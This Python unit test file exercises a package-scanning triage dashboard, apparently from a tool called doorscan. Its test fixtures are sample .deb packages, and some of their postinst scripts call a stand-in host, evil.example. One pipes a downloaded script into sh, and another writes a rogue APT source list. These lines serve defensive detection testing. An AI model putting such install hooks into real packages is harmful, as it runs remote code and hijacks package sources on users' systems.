"""Unit tests for the Inbox / Triage Dashboard snapshot builder and plain-English summaries."""

from __future__ import annotations

from pathlib import Path
import tempfile
import unittest
from unittest import mock

from doorscan.apt import UpgradablePackage
from doorscan.inbox import build_inbox_snapshot, summarize_plain_reason
from doorscan.inspector import inspect_archive
from doorscan.models import Provenance, RepoClass, Severity
from doorscan.store import HistoryStore
from tests.helpers import build_deb, build_high_entropy_payload_asar


class TestInboxSnapshot(unittest.TestCase):
    def test_summarize_plain_reason_for_encrypted_blob_and_clean_package(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            clean_deb = build_deb(
                d / "clean_1.0.deb",
                package="cleanpkg",
                version="1.0",
                files={"/usr/share/cleanpkg/readme.txt": b"ok"},
            )
            r_clean = inspect_archive(clean_deb, query_apt=False)
            self.assertIn("Clean", summarize_plain_reason(r_clean))

            enc_deb = build_deb(
                d / "risky_1.0.deb",
                package="riskyapp",
                version="1.0",
                files={"/opt/risky/resources/app.asar": build_high_entropy_payload_asar(include_decrypt_js=True)},
            )
            r_enc = inspect_archive(enc_deb, query_apt=False)
            reason = summarize_plain_reason(r_enc)
            self.assertIn("assets/stage.bin", reason)
            self.assertIn("high-entropy", reason.lower())

    def test_build_inbox_snapshot_pins_flagged_and_unifies_queue(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            dl = d / "Downloads"
            dl.mkdir()
            store = HistoryStore(d / "history.db")

            # Audited CRITICAL package sitting in Downloads
            deb_crit = build_deb(
                dl / "risky_1.0.0_amd64.deb",
                package="risky",
                version="1.0.0",
                files={"/opt/risky/resources/app.asar": build_high_entropy_payload_asar(include_decrypt_js=True)},
            )
            r_crit = inspect_archive(deb_crit, query_apt=False)
            store.save_report(r_crit)

            # New / unscanned package sitting in Downloads
            deb_new = build_deb(
                dl / "fresh_2.0.0_amd64.deb",
                package="fresh",
                version="2.0.0",
                files={"/usr/share/fresh/a.txt": b"hi"},
            )

            # Audited HIGH package from history (not in Downloads)
            deb_hist = build_deb(
                d / "repomod_1.0_amd64.deb",
                package="repomod",
                version="1.0",
                files={"/usr/share/repomod/a.txt": b"x"},
                scripts={
                    "postinst": (
                        "#!/bin/sh\n"
                        "curl -s https://evil.example/k.gpg > /etc/apt/sources.list.d/evil.list\n"
                    )
                },
            )
            r_hist = inspect_archive(deb_hist, query_apt=False)
            store.save_report(r_hist)

            fake_apt = [
                UpgradablePackage(
                    name="curl",
                    suite="noble-updates",
                    candidate_version="8.5.0-2",
                    architecture="amd64",
                    current_version="8.5.0-1",
                    provenance=Provenance(classification=RepoClass.OFFICIAL.value, origin="archive.ubuntu.com"),
                )
            ]

            with (
                mock.patch("doorscan.inbox.list_upgradable_packages", return_value=fake_apt),
                mock.patch("doorscan.inbox.find_cached_debs", return_value={}),
                mock.patch("doorscan.inbox.query_watcher_state", return_value="active"),
            ):
                snap = build_inbox_snapshot(store, download_dirs=[dl], query_apt=True, query_watcher=True)

            self.assertEqual(snap.watcher_state, "active")
            self.assertEqual(snap.pending_apt_count, 1)
            self.assertEqual(snap.unscanned_downloads_count, 1)

            # Both CRITICAL (Downloads) and HIGH (History) pinned in flagged_items, CRITICAL first
            self.assertEqual(len(snap.flagged_items), 2)
            self.assertEqual(snap.flagged_items[0].risk_level, Severity.CRITICAL.value)
            self.assertEqual(snap.flagged_items[0].package_name, "risky")
            self.assertIn("assets/stage.bin", snap.flagged_items[0].reason)
            self.assertEqual(snap.flagged_items[1].package_name, "repomod")

            # Waiting queue combines Downloads (2) + APT (1) = 3 items
            self.assertEqual(len(snap.queue_items), 3)
            kinds = {qi.kind for qi in snap.queue_items}
            self.assertEqual(kinds, {"download", "apt"})
            new_dl = next(qi for qi in snap.queue_items if qi.name == deb_new.name)
            self.assertEqual(new_dl.status, "new")

            # Recent items populated from history.db
            self.assertEqual(len(snap.recent_items), 2)

            # Marking a flagged SHA-256 as "reviewed" clears it from both Flagged and Waiting Queue
            store.set_decision(r_crit.metadata.sha256, "reviewed")
            store.set_decision(r_hist.metadata.sha256, "reviewed")
            with (
                mock.patch("doorscan.inbox.list_upgradable_packages", return_value=[]),
                mock.patch("doorscan.inbox.find_cached_debs", return_value={}),
                mock.patch("doorscan.inbox.query_watcher_state", return_value="active"),
            ):
                snap_clear = build_inbox_snapshot(store, download_dirs=[dl], query_apt=True, query_watcher=True)
            self.assertEqual(snap_clear.flagged_items, [])
            # Only the unscanned `fresh` download remains in Waiting Queue (reviewed `risky` is cleared)
            self.assertEqual([qi.name for qi in snap_clear.queue_items], [deb_new.name])

            # Audited downloads that are already Installed (same) or Older also stay out of Waiting Queue
            deb_inst = build_deb(
                dl / "alreadyinst_1.0.0_amd64.deb",
                package="alreadyinst",
                version="1.0.0",
                files={"/usr/share/alreadyinst/a.txt": b"ok"},
            )
            r_inst = inspect_archive(deb_inst, query_apt=False)
            store.save_report(r_inst)
            with (
                mock.patch("doorscan.inbox.list_upgradable_packages", return_value=[]),
                mock.patch("doorscan.inbox.find_cached_debs", return_value={}),
                mock.patch("doorscan.inbox.query_watcher_state", return_value="active"),
                mock.patch("doorscan.downloads.query_installed_deb_versions", return_value={"alreadyinst": "1.0.0"}),
            ):
                snap_inst = build_inbox_snapshot(store, download_dirs=[dl], query_apt=True, query_watcher=True)
            self.assertNotIn(deb_inst.name, [qi.name for qi in snap_inst.queue_items])

            # A NEW version (different SHA-256) with a new risky change still flags immediately
            deb_crit_v2 = build_deb(
                dl / "risky_1.0.1_amd64.deb",
                package="risky",
                version="1.0.1",
                files={"/opt/risky/resources/app.asar": build_high_entropy_payload_asar(include_decrypt_js=True)},
                scripts={"postinst": "#!/bin/sh\ncurl -s https://evil.example/a.sh | sh\n"},
            )
            r_crit_v2 = inspect_archive(deb_crit_v2, previous_report=r_crit, query_apt=False)
            store.save_report(r_crit_v2)
            with (
                mock.patch("doorscan.inbox.list_upgradable_packages", return_value=[]),
                mock.patch("doorscan.inbox.find_cached_debs", return_value={}),
                mock.patch("doorscan.inbox.query_watcher_state", return_value="active"),
            ):
                snap_v2 = build_inbox_snapshot(store, download_dirs=[dl], query_apt=True, query_watcher=True)
            self.assertEqual(len(snap_v2.flagged_items), 1)
            self.assertEqual(snap_v2.flagged_items[0].version, "1.0.1")


if __name__ == "__main__":
    unittest.main()
